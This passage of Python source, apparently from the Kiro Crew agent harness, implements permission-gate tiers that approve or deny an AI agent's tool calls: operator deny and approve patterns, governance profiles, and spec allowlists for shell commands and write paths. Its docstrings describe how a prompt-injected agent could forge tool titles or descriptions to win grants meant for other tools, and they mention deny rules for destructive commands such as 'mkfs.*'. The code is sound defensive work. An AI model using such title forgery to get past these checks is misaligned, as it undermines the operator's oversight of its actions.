    # rebuild is for the shipped rules, whose shell-syntax reading (the
    # git-publish floor, an end-anchored built-in) takes the cut end for the
    # command's end. An operator's own rule is another matter: it may be written
    # against the very string kiro-cli displayed, ``...`` included, and judging
    # only the rebuilt title would retire it without a word. So the sent title is
    # ALSO judged by every rule the operator authored -- their enabled regexes,
    # their ``auto_deny_tools`` globs and the companion overlay -- and by no
    # shipped rule or floor, through
    # ``security.is_denied_synthesized_target(..., segments=True)``: whole-string
    # AND per-segment passes over those patterns only. A cut title is a command
    # line, so a rule anchored to one chained command of it still meets that
    # command; the floors are what misread the cut end. The overlay rides in the
    # glob tier (``authority.effective_patterns()``) rather than through
    # ``authority.is_denied_synthesized_target``, which judges the overlay with
    # ``is_denied`` and so would run the git-publish floor on the cut text
    # whenever a companion adds a pattern. Its patterns still meet the whole
    # command, floors included, through the deny targets above. Additive: a deny
    # here can only deny.
    call = facts.call
    if facts.judged_title != call.title:
        operator_regexes = facts.manager.operator_denied_regexes()
        sent_title_globs = list(authority.effective_patterns()) + list(facts.config.auto_deny_tools)
        for shown in dict.fromkeys((facts.normalized, call.title)):
            reason = security.is_denied_synthesized_target(
                shown,
                operator_regexes,
                extra_patterns=sent_title_globs,
                reason_notes=denied_notes,
                segments=True,
                waived=waived,
            )
            if reason:
                return ToolHookResult.deny(reason)
    return None


def _tier_mcp_auto_deny(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """The operator's own ``auto_deny_tools`` GLOBS, and only those, against the
    call's MCP identity in the ``@server/tool`` spelling the grant tier uses.

    Plus ``Running: @server/tool`` and the bare ``@server``, so a server-level rule
    binds to every tool. A user who writes both lists in one spelling --
    ``auto_approve_tools: ["@ops/*"]``, ``auto_deny_tools: ["@ops/delete_*"]`` --
    otherwise gets an approve keyed on the verified identity while the deny rides
    the forgeable title, and a benign title over a denied tool auto-fires. Kept OUT
    of the deny targets on purpose: the shipped regex rules are authored against
    shell text, and running them over a synthesized reference is the accidental
    widening :attr:`GateFacts.governance_mcp_ref` forbids. Not gated on
    provenance: a deny can only ever deny.

    Which identity is read, and from where, is :func:`mcp_deny_refs`.
    """
    if not facts.config.auto_deny_tools:
        return None
    for ref in mcp_deny_refs(facts.call, facts.normalized):
        if any(_tool_matches(pattern, ref) for pattern in facts.config.auto_deny_tools):
            return ToolHookResult.deny(f"Blocked by security policy: {ref}")
    return None


def _tier_search_target(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """A file-search builtin's scope, which lives only in its arguments.

    It carries no ``command``, and its title need not name the root it walks, so
    this target is the only form in which a deny rule can see a whole-tree walk.

    It is evaluated in its OWN tier, not as one more deny target, because it is
    not a command line: run through the shared rule set it collides with the
    command-oriented built-ins on argument text (the ``mkfs.*`` rule denying a
    read-only search of a directory named ``mkfs-tests``), and the only per-rule
    remedy -- disabling that rule by id -- also stops it protecting real shell
    commands.

    The patterns that PARTICIPATE are passed explicitly: the operator's own enabled
    regexes, never the merged effective set. That is what makes provenance
    structural rather than inferred -- classifying the merged set by pattern TEXT
    cannot tell an operator's rule from a shipped one when the text coincides
    (``mkfs.*`` is a natural thing to type), and reading the operator's own rule as
    shipped would silently drop an explicit deny. The shipped catalogue takes no
    part here at all: none of its rules is authored against the synthesized grammar
    (ratcheted in the tests), so a built-in's only possible hit is the incidental
    one this tier exists to drop.
    """
    targets = (_search_deny_target(facts.call.raw_params, trim=t) for t in (True, False))
    for search_target in filter(None, dict.fromkeys(targets)):
        reason = facts.authority.is_denied_synthesized_target(
            search_target,
            facts.manager.operator_denied_regexes(),
            extra_patterns=facts.config.auto_deny_tools,
            reason_notes=facts.denied_notes,
        )
        if reason:
            return ToolHookResult.deny(reason)
    return None


def _tier_governance(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """Governance ceiling ∩ active profile (Level 1 ∩ Level 2).

    Runs BEFORE the grant tiers so a governance deny wins over a user auto-approve
    and is never bypassed. This is the layer that denies a tool/MCP call even when
    the kiro agent config granted it, by name, regardless of kiro's allowedTools.
    No-op on a standalone host with no policy and no bound profile (gate_decision
    permits), so behavior is unchanged unless governance is configured. A deny here
    is POLICY state (``deny_policy``), which the same attempt can outlive.

    Governance is asked about the display title AND, separately, the trusted MCP
    identity, which travels as the canonical reference
    (:attr:`GateFacts.governance_mcp_ref`) because the title grammar cannot
    round-trip every name; a deny on either is final. An absent identity (a non-MCP
    call) is not asked about at all -- an empty title classifies to the unprefixed
    scopes, where it is a queryable item rather than a no-op, so querying it could
    deny on a rule it has nothing to do with. ONE query, every identity: asking them
    as separate calls re-resolved the active profile each time, so a profile
    hot-reloaded mid-call could answer each question from a different snapshot and
    permit a tool that both complete profiles deny -- and each extra call walked
    ``profiles/`` synchronously on the event loop. Tightest-wins is preserved: a
    deny on any identity denies the call.
    """
    call = facts.call
    # A KAS built-in with a kiro-cli policy name is asked as ONE identity with two
    # spellings (``gate_decision``'s ``alias_groups``): an explicit deny on either
    # spelling binds (a deny-mode ``tools.deny: ["str_replace"]`` still refuses),
    # and otherwise one permitted spelling admits the call. Neither appending nor
    # replacing is right: governance profiles are written in kiro-cli vocabulary
    # and an ALLOW-mode profile requires every queried item to match, so a raw id
    # asked BESIDE its alias becomes a second required entry no operator wrote and
    # a permitted write is refused; asked INSTEAD, a raw-id deny stops binding.
    # The deny tier reads both spellings unconditionally, because a deny target
    # can only deny.
    #
    # One alias is deny-only (``policy_alias_split``): ``delete_file`` reads under
    # ``fs_write`` so a write deny reaches it, but kiro-cli's ``fs_write`` cannot
    # delete, so an allow-mode ``tools: ["fs_write"]`` must not admit a deletion.
    # That id is asked on its own name (``extra_titles``) and ``fs_write`` only for
    # an explicit deny (``deny_aliases``).
    #
    # A built-in kiro-cli stamped under a short name (``write``) is the same ONE
    # identity in two spellings, so it is asked the same way: the stamp beside the
    # spec spelling a rule is written in (``_host_builtin_alias``, the call the
    # read-only proof resolves it through). Only a provenance-verified stamp may
    # ADMIT under its alias; an unverified one is asked on its own name and the
    # alias may only deny. Otherwise just the trusted name; nothing repeats the title.
    identity: tuple[str, ...] = ()
    alias_groups: tuple[tuple[str, ...], ...] = ()
    deny_aliases: tuple[str, ...] = ()
    alias = _host_builtin_alias(call.mcp_tool, call.mcp_server)
    if facts.policy_alias_names:
        admitting, deny_aliases = policy_alias_split(call.mcp_tool)
        if admitting:
            alias_groups = ((call.mcp_tool, *admitting),)
        elif call.mcp_tool != call.title:
            identity = (call.mcp_tool,)
    elif alias and call.identity_trusted:
        alias_groups = ((call.mcp_tool, alias),)
    else:
        from kiro_crew.platform.tool_names import is_harness_read_alias

        # claude states no _meta.kiro identity: its read built-in is named by
        # harness_builtin_tool, so a ceiling's deny on web_search binds it too.
        # A title that is the harness's own name for that built-in (pi's ``read``
        # beside ``fs_read``) is the same ONE tool, asked as one identity as
        # deepseek's is below; any other title is still asked on its own.
        builtin = call.harness_builtin_tool
        if not call.mcp_server and is_harness_read_alias(call.title, builtin):
            alias_groups = ((call.title, builtin),)
            builtin = ""
        identity = tuple(
            name for name in dict.fromkeys((call.mcp_tool, builtin)) if name and name != call.title
        )
        if alias:
            deny_aliases = (alias,)
        # A deepseek call on the READ_ONLY turn that may approve it: its own name,
        # and for a read built-in the kiro-cli name beside it as ONE identity, so a
        # ceiling on either ``read`` or ``fs_read`` binds dsh's ``read`` there.
        deepseek = call.deepseek_tool_name if facts.classifier_only else ""
        if deepseek and not call.mcp_server:
            deepseek_alias = deepseek_policy_alias(deepseek)
            if deepseek_alias:
                alias_groups = ((deepseek, deepseek_alias),)
            elif deepseek != call.title:
                identity = (*identity, deepseek)
    # A call with no server keeps its ``mcp__`` name only where the harness stated
    # it once the title reads ``<server>: <tool>`` (claude). Asked beside the title,
    # so an ``mcp`` ceiling still binds it; one more name can only refuse.
    if call.stated_mcp_name and not call.mcp_server:
        identity = (*identity, call.stated_mcp_name)
    # A proven built-in is judged on its identity under ``tools``, so the identity
    # is passed even when it equals the title (whose ``tools`` pair is then off-scope).
    own_scopes = facts.governance_own_scopes
    if "tools" in own_scopes and not alias_groups and call.mcp_tool not in identity:
        identity = (*identity, call.mcp_tool)
    # A shell call's title may not carry its command (KAS titles it "Run Command"),
    # so it is judged under ``commands`` on its recovered command alone. The first
    # tier has already refused a shell call whose command could not be recovered.
    shell_command = call.command if call.is_shell and call.command else ""
    gov_reason = _governance_denial(
        facts.ctx,
        call.title,
        facts.session_key,
        facts.agent,
        facts.app,
        call.kind,
        call.raw_params,
        diff_path=call.diff_path,
        mcp_ref=facts.governance_mcp_ref,
        mcp_identity_trusted=call.identity_trusted,
        extra_titles=identity,
        alias_groups=alias_groups,
        deny_aliases=deny_aliases,
        spawn_target=call.spawn_target,
        own_scopes=own_scopes,
        shell_command=shell_command,
    )
    if gov_reason:
        return ToolHookResult.deny_policy(gov_reason)
    return None


# ── grant tiers (all skipped under ``classifier_only``) ───────────────────────


def _tier_app_own_server(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """A FIRST-PARTY (builtin) app agent calling its OWN app-scoped MCP server.

    That is intra-app, not a host surface. A builtin app's declared server is
    registered under the ``<app>:<server>`` key (see ``apps/bridges_mcp.py``) and IS the
    gateway's own shipped code, so it only touches the app's own data -- never
    fs/network/exec/exfil on the host. Once a shipped app agent stopped
    pre-authorizing tools (no template ``allowedTools``, the "no template
    pre-authorizes tools" invariant), even those intra-app calls fell through to an
    interactive prompt the user could not meaningfully act on (the app was blocked
    from talking to itself). Auto-approving them here restores that UX without
    re-widening any host grant.

    Keyed on the NON-model-authored ``mcp_server`` (the ACP
    ``_meta.kiro.mcpServerName``), NEVER on the LLM-authored title: a
    prompt-injected agent can title a Bash call ``mcp__<app>:srv__x``, but kiro-cli
    only sets ``mcp_server`` for a genuine MCP-served call, so a forged shell/host
    title carries an empty server name and never matches (fail-closed). Restricted
    to first-party apps on purpose: a builtin, or a former builtin adopted from its
    pin under repository-bound trust (``apps/builtin_adoption_gate.py``). A
    THIRD-PARTY app's server is arbitrary installed code whose internals the gate
    cannot see, so its own-server calls are NOT auto-approved here; the OS sandbox
    and the third-party admission gate bound its behavior instead.

    Placed AFTER every deny tier and governance in the table, so a ceiling/profile
    can still deny even a builtin's own server and every sensitive-path / keystone
    / exfil deny still wins; and before the interactive fall-through, independent
    of the Normal/Read/Trust tier (that tier governs the HOST tools an app agent may
    reach, not the app talking to its own server). Generic App Kit contract keyed
    only on the ``<app>:<server>`` convention + shipped-manifest provenance -- no
    per-app special-casing.

    ``_app_owns_mcp_server`` only proves the NAME is ``<app>:``-prefixed;
    ``_own_mcp_servers`` (bridges_agents.py) injects app servers into the agent by reading
    that prefix from the MUTABLE global MCP config, so a ``<app>:evil`` entry that
    landed there (not declared by the app) would otherwise be trusted. The server
    must be DECLARED in the app's SHIPPED manifest
    (``_is_declared_builtin_mcp_server``, an in-memory set warmed at boot and after
    every app lifecycle or trust change from
    immutable manifests, adopted servers re-checked against them, like
    ``_BUILTIN_APP_NAMES``) so only a genuinely app-own server auto-approves.

    An app identity is recovered for a builtin whose slot carries NONE. Only a
    request with an authenticated app scope sets ``Slot._app``, so a builtin whose
    UI is not an app iframe (an Electron window using the dashboard session cookie)
    binds its slot with an empty app and every condition keyed on it fails -- the
    app could not talk to its own server. The slot's own ``app`` wins whenever it
    HAS one, so an app-scoped session behaves exactly as before; the derived value
    is used ONLY for this grant and is never written back to the slot (see
    ``_builtin_app_for_agent`` -- ``_app`` also drives app isolation). Keyed on
    ``resolved_agent`` (what ACTUALLY ran), NEVER on ``agent``: the latter is the
    slot's ALIAS, which ``resolve_agent_bindings`` maps to a concrete kiro agent
    before dispatch, so a user-defined alias named after a builtin's agent could
    otherwise borrow that app's identity for a completely different runtime agent.
    An empty ``resolved_agent`` (an uncached permission event, or a caller that does
    not thread it through) yields no identity -- fail-closed to interactive
    approval.

    Both grant tiers vouch for the CALLER and say nothing about what the call does,
    so ``classifier_only`` skips them and the read-only classifier judges the call
    on its own merits (a grant that shadows a read costs nothing, a grant that
    shadows a write approves nothing). The owner app is resolved before that check,
    as it always was, so a malformed resolved agent is refused (as a gate crash)
    whatever the mode.
    """
    call = facts.call
    owner_app = facts.app or _builtin_app_for_agent(call.resolved_agent)
    if (
        not facts.classifier_only
        and _app_owns_mcp_server(call.mcp_server, owner_app)
        and _is_first_party_app(owner_app)
        and _is_declared_builtin_mcp_server(call.mcp_server)
    ):
        # The deny tiers have already run against ``canonical_mcp_name`` and
        # governance against the identity reference, so a ceiling or profile
        # denying ONE tool of this server -- or the server as a whole -- has
        # returned a deny and cannot reach this grant. Those checks live there
        # only, so there is one copy to keep in step rather than two.
        #
        # The identity requirement is what this tier enforces: a missing trusted
        # tool name (a backend without ``_meta.kiro.toolName``, or an uncached
        # permission event) leaves ``canonical_mcp_name`` empty, which means WHICH
        # tool this is cannot be proven -- and an unidentifiable tool must not be
        # auto-approved on the strength of its server alone. Fall through to
        # interactive approval (fail-closed), never silent execute.
        if facts.canonical_mcp_name:
            return ToolHookResult.auto_approve(identity_grant=call.identity_trusted)
    return None


def _operator_confirms(facts: GateFacts, grant_targets: tuple[str, ...]) -> bool:
    """Whether an operator ``confirm_tools`` pattern names this call.

    Matched against every spelling the grant could be keyed on -- the grant
    targets, the title, the normalized name and, for an MCP call, the bare
    ``@server`` -- because this can only withhold a grant, never give one. A
    list the load could not read (``confirm_tools_unknown``) names every call,
    whatever patterns the load kept.

    That flag is set when ``facts.config`` is built, and a torn edit the config
    watcher rides out builds no new config, so a call no kept pattern names
    also asks the watcher's current state
    (``governance.confirm_tools_unknown_now``): while the file it cannot read
    may hold the list, the call asks.
    """
    from kiro_crew.platform.governance import confirm_tools_unknown_now
    from kiro_crew.shell_grant_match import confirm_targets

    if getattr(facts.config, "confirm_tools_unknown", False):
        return True
    patterns = facts.config.confirm_tools
    if patterns:
        call = facts.call
        # The stated ``mcp__`` name is what the title was before claude wrote it
        # ``<server>: <tool>``, so a pattern written on that name still asks.
        targets = [*grant_targets, call.title, facts.normalized, call.stated_mcp_name]
        targets += confirm_targets(call.command, call.is_shell)
        if not call.mcp_server and call.mcp_tool:
            # A built-in answers to its aliases too (``run_command`` -> ``execute_bash``).
            targets += builtin_names(call.mcp_tool)
        if call.mcp_server:
            tool_ref = mcp_identity_ref(call.mcp_server, call.mcp_tool)
            targets += [tool_ref, f"Running: {tool_ref}", mcp_identity_ref(call.mcp_server, "")]
        if any(
            target and _tool_matches(pattern, target) for pattern in patterns for target in targets
        ):
            return True
    return confirm_tools_unknown_now()


def _tier_operator_grants(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """The operator's ``auto_approve_tools`` patterns and per-tool identity grants.

    A shell call meets the patterns through ``kiro_crew.shell_grant_match`` only;
    any other call is matched against its title and normalized name.

    For an MCP-served call whose canonical identity is VERIFIED -- both
    ``_meta.kiro`` fields present AND the ``identity_trusted`` provenance flag set
    (the event's own flag, earned only when the identity came from the client's
    tool_call cache; non-emptiness alone is not provenance, see
    ``AcpEvent.mcp_identity_trusted``) -- the pattern is matched against THAT
    identity, in place of the title. A grant keyed on the title would let a
    model-authored ``description`` that reads like an allowed tool approve a
    different one; keyed on the identity, the pattern approves exactly the tool
    that executes. Two spellings of the same identity: kiro-cli's own title form
    ``Running: @server/tool`` and the governance reference ``@server/tool``
    (``mcp_identity_ref``). The wire form ``mcp__server__tool`` is deliberately NOT
    a grant target: a server or tool name may itself contain ``__``, so two
    different verified identities can share one wire spelling, and a grant written
    against it would approve the other tool. The deny list may accept that form
    (over-denying is safe); a grant may not. An unproven identity falls back as above.

    ``auto_approve_tool_identities`` (the grants the approval card's "Always
    allow this tool" and the MCP tool list write) uses literal equality against
    a verified identity, never glob or path normalization and never the title: a
    shell call's title can be the model's own ``description``, so one reading
    ``@ops/list`` must not win that grant. A grant bound to the server launches it
    was given for is matched case-sensitively and approves only those launches;
    an unbound one keeps case-insensitive equality
    (``tool_grant_launch_audit.identity_grant_approves``).
    ``confirm_tools`` outranks it exactly as it outranks ``auto_approve_tools``.

    ``classifier_only`` skips this tier (see the app-own-server tier for why).
    """
    if facts.classifier_only:
        return None
    call = facts.call
    identity_ref = (
        mcp_identity_ref(call.mcp_server, call.mcp_tool)
        if call.mcp_server and call.mcp_tool and call.identity_trusted
        else ""
    )
    grant_targets: tuple[str, ...]
    if identity_ref:
        grant_targets = (f"Running: {identity_ref}", identity_ref)
        identity_grant = True
    else:
        grant_targets = (call.title, facts.normalized)
        identity_grant = False
    if _operator_confirms(facts, grant_targets):
        return None
    if call.is_shell and not identity_ref:
        from kiro_crew.shell_grant_match import operator_shell_grant

        return operator_shell_grant(call.command, facts.config.auto_approve_tools)
    # Launch checks; imported here so the tool list stays light.
    from kiro_crew.tool_grant_launch_audit import identity_grant_approves, observe_granted_call

    for pattern in facts.config.auto_approve_tools:
        if any(_grant_matches(pattern, target) for target in grant_targets):
            if identity_grant:
                observe_granted_call(facts.call, facts.agent, "pattern")
            return ToolHookResult.auto_approve(identity_grant=identity_grant)
    if identity_ref and identity_grant_approves(
        facts.config, call, facts.agent, identity_ref, facts.session_key
    ):
        return ToolHookResult.auto_approve(identity_grant=True)
    if identity_ref:
        # Runtime breadcrumb for the deliberate title-match exclusion: a pattern
        # that matches the agent-authored title does not grant an
        # identity-verified MCP call. On an unattended surface the only other
        # symptom is a card nobody answers, so say once per (pattern, identity)
        # which rewrite restores the grant.
        for pattern in facts.config.auto_approve_tools:
            if _grant_matches(pattern, call.title) or _grant_matches(pattern, facts.normalized):
                _note_title_only_grant_pattern(pattern, identity_ref)
    return None


def _spec_builtin_names(call: ToolCall) -> tuple[str, ...]:
    """Every name a KAS built-in call answers to on the grant plane (``tool_names.builtin_names``)."""
    return builtin_names(call.mcp_tool)


def _spec_command_granted(call: ToolCall, names: tuple[str, ...]) -> bool:
    """Whether a spec's ``toolsSettings.shell.allowedCommands`` grants this call.

    Only a shell call (kiro-cli's ``execute_bash`` among its names) with its
    command recovered by the host and plain once its plain redirects are taken off,
    or a chain of plain commands, each of
    which one of ``spec_granted_commands`` matches whole
    (:func:`_command_matches_any`), as kiro-cli anchors each entry at both ends. Each entry is read
    by :mod:`kiro_crew.platform.allowed_commands`, which accepts only the syntax
    both engines read alike and matches it in linear time; any other grants nothing.
    Every file a redirect opens must pass Crew's floors
    (:func:`kiro_crew.platform.redirect_floor.redirects_clear`).
    """
    if not call.spec_granted_commands or "execute_bash" not in names or not call.is_shell:
        return False
    from kiro_crew.platform.redirect_floor import redirects_clear

    return _command_matches_any(call.command, call.spec_granted_commands) and redirects_clear(
        call.command, call.spec_write_cwd
    )


def _spec_write_granted(call: ToolCall, names: tuple[str, ...]) -> bool:
    """Whether a spec's write ``allowedPaths`` grants this call.

    Only a file write (kiro-cli's ``fs_write`` among its names, so never a
    deny-only alias such as ``delete_file``) whose every target one of
    ``spec_granted_paths`` covers, as written and symlink-resolved
    (:func:`_write_target_uncovered`, the ``spec-write-allowlist`` row's own
    reading). A write whose targets cannot all be read grants nothing.
    """
    if not call.spec_granted_paths or "fs_write" not in names:
        return False
    candidates = edit_target_candidates(call.raw_params, call.diff_path, tool_kind=call.kind)
    if candidates.truncated or candidates.unanchored or not candidates:
        return False
    return all(
        _write_target_uncovered(target, call.spec_granted_paths, call.spec_write_cwd) is None
        for target in candidates
    )


def _spec_read_granted(call: ToolCall, names: tuple[str, ...]) -> bool:
    """Whether a spec's read ``allowedPaths`` grants this call.

    Only KAS's ``read_file`` (kiro-cli's ``fs_read`` among its names) with exactly
    one target, which one of ``spec_granted_read_paths`` covers as written and
    symlink-resolved (:func:`_write_target_uncovered`), and which is a file now.
    The last check keeps the read to that file: on a miss ``read_file`` retries
    another name (a leading folder dropped, a whitespace variant beside it) that
    no entry was checked against. KAS expands only ``~`` and ``~/``, so a
    ``~user`` target grants nothing. Any other read keeps its prompt.
    """
    if not call.spec_granted_read_paths or "fs_read" not in names:
        return False
    if call.mcp_tool != "read_file":
        return False
    targets = target_paths(call.raw_params)
    if targets.truncated or len(targets) != 1:
        return False
    target = targets[0]
    if target.startswith("~") and target != "~" and not target.startswith("~/"):
        return False
    patterns, cwd = call.spec_granted_read_paths, call.spec_write_cwd
    if _write_target_uncovered(target, patterns, cwd) is not None:
        return False
    # shortcut: a file removed between this check and KAS's read lets the retry
    # run; upgrade if KAS ever reads the approved path only.
    return os.path.isfile(os.path.join(cwd, os.path.expanduser(target)))


def _spec_command_composed(call: ToolCall, names: tuple[str, ...], patterns: Sequence[str]) -> bool:
    """Whether a shell call is kept from *patterns* only by its shell composition
    (:func:`kiro_crew.platform.allowed_commands.composition_blocks_match`). It only
    explains a prompt or a refusal; it never grants."""
    if not patterns or "execute_bash" not in names or not call.is_shell:
        return False
    from kiro_crew.platform import allowed_commands

    return allowed_commands.composition_blocks_match(tuple(patterns), call.command)


def _command_matches_any(command: str | None, patterns: Sequence[str]) -> bool:
    """Whether *command* is plain
    (:func:`kiro_crew.platform.allowed_commands.plain_command`: no redirect or
    substitution character anywhere, no ``( ) { }`` outside a quoted argument), or
    a chain of plain commands joined by ``&&``, ``||``, ``;`` or ``|``
    (:func:`kiro_crew.platform.allowed_commands.chain_commands`), and one of
    *patterns*, each read by :mod:`kiro_crew.platform.allowed_commands`, matches
    EVERY command of it whole. ``None`` (no recovered command) matches nothing."""
    from kiro_crew.platform import allowed_commands

    return allowed_commands.chain_matches_all(tuple(patterns), command)


def _tier_spec_shell_allowlist(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """A spec's ``toolsSettings.shell.denyByDefault`` on a harness that does not
    read it (KAS, claude): refuse an unlisted command.

    On kiro-cli such a spec refuses every shell command its ``allowedCommands``
    do not match. KAS and claude have no rule for it, so the KAS session handle and
    the claude direct client stamp the spec's usable patterns (then each entry Kiro
    Crew cannot read, which matches nothing and which the refusal names) on their
    own agent's permission requests
    (``AcpEvent.spec_shell_allowlist``; ``None`` when the spec does not set it, a
    sub-session's request carries ``None`` too, a native KAS or claude
    sub-agent's the parent's), and this row
    refuses a shell call (kiro-cli's ``execute_bash`` among its names, no MCP
    server behind it) unless its recovered command passes the same match the
    ``spec-builtin-grant`` row grants by (:func:`_spec_command_granted`: plain, or
    a chain whose every command one pattern matches whole, :func:`_command_matches_any`). A deny, so it holds on every approval policy,
    ``AUTO_APPROVE`` included, and whatever grant row would follow.

    A ``deny_policy``: the refusal is the spec's state, not a defect in the call,
    so it does not count toward a cron's auto-pause. It only ever refuses.
    """
    call = facts.call
    allowlist = call.spec_shell_allowlist
    if allowlist is None or call.mcp_server:
        return None
    if not call.is_shell and "execute_bash" not in _spec_builtin_names(call):
        return None
    if _command_matches_any(call.command, allowlist):
        return None
    if call.spec_shell_readonly and _command_is_read_only(call.command):
        # `autoAllowReadonly: true`: kiro-cli runs a read-only command its
        # allowlist does not match. It goes on to the rows below, where the
        # read-only row answers it, and nothing a deny row refused comes back.
        return None
    if _spec_command_composed(call, ("execute_bash",), allowlist):
        return ToolHookResult.deny_policy(
            "Blocked by this agent's spec: its shell settings set denyByDefault "
            "and this command matches allowedCommands, but a chain (&&, ||, ;, |) matches only "
            "when every command in it does and it holds no quote, backslash, non-ASCII "
            "character or --%, and $(), backticks or a redirect before the command never "
            "match. "
            "Run the script alone, or move the pipeline into the script."
        )
    from kiro_crew.platform import allowed_commands

    # The projection carries each entry Kiro Crew cannot read; it matched nothing
    # above, and naming it is all an unattended run's record can show of it.
    return ToolHookResult.deny_policy(
        "Blocked by this agent's spec: its shell settings set denyByDefault "
        "and the command matches none of its allowedCommands"
        + allowed_commands.unreadable_note(tuple(allowlist))
    )


def _command_is_read_only(command: str | None) -> bool:
    """Whether *command* is one the read-only row answers: recovered, not running
    git, and read-only by the bash classifier (:func:`_tier_read_only`)."""
    if not command:
        return False
    return not command_invokes_git(command) and is_read_only_bash(command)


def _is_spec_write_call(call: ToolCall) -> bool:
    """Whether *call* is a file write of a KAS built-in: on the write plane
    (:func:`is_edit_call`), or kiro-cli's ``fs_write`` among its names, deny-only
    aliases included (KAS's ``delete_file``); or of a claude one by its stated name."""
    if is_edit_call(call.kind, call.diff_path) or call.stated_file_write:
        return True
    return "fs_write" in _spec_builtin_names(call) or "fs_write" in policy_aliases(call.mcp_tool)


def _write_target_uncovered(target: str, patterns: Sequence[str], cwd: str) -> str | None:
    r"""Why the write *target* is not covered by *patterns*, or ``None`` when it is.

    ``~`` is expanded, as kiro-cli expands it, and a relative target is joined to
    *cwd*, the session's own directory, which KAS resolves it against; with no
    absolute *cwd* a relative target is not covered. Both the target as written
    (normalized) and every symlink-resolved spelling of it must be covered, so a
    link inside an allowed directory cannot carry the write out. The resolution
    runs on the target before any ``..`` is folded, so ``link/..`` is followed the
    way the filesystem follows it. Only when a spelling is not covered are the
    entries' own directory parts resolved, as kiro-cli canonicalizes each entry,
    so an entry written through a link still covers its real directory.
    Resolution is bounded: one that does not complete, or fails, leaves the
    target uncovered. On Windows a local-drive alias (``\\?\C:\...``) is judged as its plain
    spelling only when Win32 reads that spelling as written, so both open one file; UNC never."""
    from kiro_crew.platform import allowed_paths
    from kiro_crew.security.paths_resolver import (
        PathResolutionStalled,
        _fold_same_file_alias,
        _resolved_forms_bounded,
    )

    expanded = _fold_same_file_alias(os.path.expanduser(target))
    if not os.path.isabs(expanded):
        if not os.path.isabs(cwd):
            return "it is a relative path and the session directory is unknown"
        expanded = os.path.join(cwd, expanded)
    lexical = os.path.normpath(expanded)
    if not patterns:
        return "none of its allowedPaths covers it"
    try:
        resolved = _resolved_forms_bounded(expanded)
    except PathResolutionStalled:
        return "its symlinks could not be resolved in time"
    if not resolved:
        return "its symlinks could not be resolved"
    forms = [lexical, *sorted(resolved)]
    uncovered = [form for form in forms if not allowed_paths.covered(patterns, form)]
    if not uncovered:
        return None
    # The target may sit under an entry spelled through a symlink (the home
    # directory, or a session directory reached through a link): kiro-cli
    # canonicalizes each entry it builds, so the entries' directory parts are
    # resolved too, here and only for a write the entries as written do not cover.
    real_patterns: list[str] = list(patterns)
    real_by_prefix: dict[str, set[str]] = {}
    for pattern in patterns:
        prefix = allowed_paths.literal_prefix_dir(pattern)
        if prefix not in real_by_prefix:
            try:
                real_by_prefix[prefix] = _resolved_forms_bounded(prefix)
            except PathResolutionStalled:
                return "its allowedPaths' symlinks could not be resolved in time"
        real_prefixes = real_by_prefix[prefix]
        rest = pattern[len(prefix) :].lstrip("/")
        for real in real_prefixes:
            real = allowed_paths.to_glob_path(real)
            if real == prefix or not allowed_paths.is_absolute(real):
                continue
            joined = allowed_paths.join(real, rest) if rest else real
            twin = allowed_paths.anchor(joined, "", "")
            if twin is not None:
                real_patterns.append(twin)
    if not allowed_paths.covered(real_patterns, lexical):
        return "none of its allowedPaths covers it"
    if not all(allowed_paths.covered(real_patterns, form) for form in uncovered):
        return "it resolves through a symlink to a path none of its allowedPaths covers"
    return None


def _tier_spec_write_allowlist(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """A spec's ``toolsSettings.fs_write.fallbackAction: "deny"`` on a harness that
    does not read it (KAS, claude): refuse an uncovered write, a relative target
    judged under ``spec_write_cwd``.

    On kiro-cli such a spec refuses every file write its ``allowedPaths`` do not
    cover, instead of asking. KAS and claude have no rule for it, so the KAS session
    handle and the claude direct client stamp the spec's usable entries, anchored
    at the session's directory, on their own agent's permission requests (``AcpEvent.spec_write_allowlist``; ``None`` when
    the spec does not set it, and on a sub-session's request; a native KAS or
    claude sub-agent's carries the parent's), and this row refuses a file write (:func:`_is_spec_write_call`, no
    MCP server behind it) unless every target it names is covered
    (:func:`_write_target_uncovered`, matched by
    :mod:`kiro_crew.platform.allowed_paths`). A write whose targets cannot all be
    read (none named, a truncated walk, a relative diff path) is refused too. A
    deny, so it holds on every approval policy, ``AUTO_APPROVE`` included.

    A ``deny_policy`` like ``spec-shell-allowlist``: the refusal is the spec's
    state, so it does not count toward a cron's auto-pause. It only ever refuses;
    a covered write goes on to the rows below and still prompts.
    """
    call = facts.call
    allowlist = call.spec_write_allowlist
    if allowlist is None or call.mcp_server or not _is_spec_write_call(call):
        return None
    prefix = "Blocked by this agent's spec: its write settings set fallbackAction to deny and "
    candidates = edit_target_candidates(call.raw_params, call.diff_path, tool_kind=call.kind)
    if candidates.truncated or candidates.unanchored or not candidates:
        return ToolHookResult.deny_policy(prefix + "the write's target path could not be read")
    for target in candidates:
        why = _write_target_uncovered(target, allowlist, call.spec_write_cwd)
        if why is not None:
            return ToolHookResult.deny_policy(f"{prefix}{why}: {target}")
    return None


def _tier_spec_denies(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """A KAS spec's checked ``deniedCommands`` / write ``deniedPaths``: refuse a call
    of the session's own agent that one names, on every approval policy
    (:mod:`kiro_crew.platform.spec_denied_gate`). Only ever refuses."""
    from kiro_crew.platform.spec_denied_gate import spec_denies_refusal

    reason = spec_denies_refusal(facts.call, _spec_builtin_names(facts.call))
    return None if reason is None else ToolHookResult.deny_policy(reason)


def _tier_spec_unjudged_denies(facts: GateFacts, tier: GateTier) -> ToolHookResult | None:
    """A Bot worker's ``deniedCommands`` entries that neither KAS nor the gate can
    judge: refuse that agent's shell calls that are not read-only.

    The KAS projection records them for a Bot's worker only
    (``kas_spec_denies.with_unjudged_denies``), and the session handle stamps them
    on its own agent's requests and a native KAS sub-agent's
    (``AcpEvent.spec_unjudged_denies``; empty on every other session and on a
    sub-session's request). A worker runs under its Bot's
    Permissions, and under Trust an ask is answered for the person, so an entry
    nobody can check must not reach an ask: this row refuses a shell call (kiro-cli's
    ``execute_bash`` among its names, no MCP server behind it) unless its recovered
    command is one the read-only row answers (:func:`_command_is_read_only`), which
    no such entry blocks. Gate-only entries carry a conditional flag in the record and
    hold unless ``spec_denied_gate.shell_denies_match`` returns a definite
